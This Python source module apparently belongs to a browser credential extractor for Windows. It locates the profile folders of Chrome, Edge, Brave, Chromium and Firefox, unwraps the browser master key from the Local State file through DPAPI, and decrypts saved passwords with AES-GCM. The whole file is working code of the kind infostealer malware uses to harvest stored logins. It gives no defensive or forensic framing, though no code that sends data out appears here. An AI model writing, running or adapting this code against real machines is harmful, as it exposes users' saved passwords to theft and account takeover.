import base64
import json
import os
from pathlib import Path
from typing import Dict, List, Tuple, cast

from Crypto.Cipher import AES

from .base import BaseBrowserExtractor


class WindowsBrowserExtractor(BaseBrowserExtractor):
    """
    Windows specific implementation leveraging win32crypt and DPAPI
    across all installed browser profiles.
    """

    BROWSER_PATHS: Dict[str, Tuple[str, str]] = {
        "Chrome": ("Google", "Chrome"),
        "Edge": ("Microsoft", "Edge"),
        "Brave": ("BraveSoftware", "Brave-Browser"),
        "Chromium": ("Chromium", ""),
    }

    def __init__(self) -> None:
        super().__init__()
        user_profile = Path(os.environ.get("USERPROFILE", ""))
        self._user_local = user_profile / "AppData" / "Local"
        appdata = os.environ.get("APPDATA")
        self._user_roaming = (
            Path(appdata) if appdata else user_profile / "AppData" / "Roaming"
        )

    def get_base_paths(self, browser: str) -> List[Path]:
        if browser not in self.BROWSER_PATHS:
            return []
        vendor, name = self.BROWSER_PATHS[browser]
        return [self._user_local / vendor / name / "User Data"]

    def get_firefox_base_paths(self) -> List[Path]:
        return [self._user_roaming / "Mozilla" / "Firefox" / "Profiles"]

    def get_encryption_key(self, local_state_path: Path) -> bytes:
        try:
            import win32crypt  # type: ignore
        except ImportError:
            return b""

        try:
            with open(local_state_path, "r", encoding="utf-8") as file:
                state_data = json.loads(file.read())

            encoded_key = str(state_data.get("os_crypt", {}).get("encrypted_key", ""))
            key = base64.b64decode(encoded_key)[5:]
            return cast(
                bytes, win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
            )
        except Exception:
            return b""

    def decrypt_password(self, encrypted_password: bytes, key: bytes) -> str:
        try:
            iv = encrypted_password[3:15]
            password_payload = encrypted_password[15:]
            cipher = AES.new(key, AES.MODE_GCM, iv)
            return cipher.decrypt(password_payload)[:-16].decode()
        except Exception:
            try:
                import win32crypt  # type: ignore

                decrypted = win32crypt.CryptUnprotectData(
                    encrypted_password, None, None, None, 0
                )[1]
                return str(decrypted)
            except Exception:
                return ""
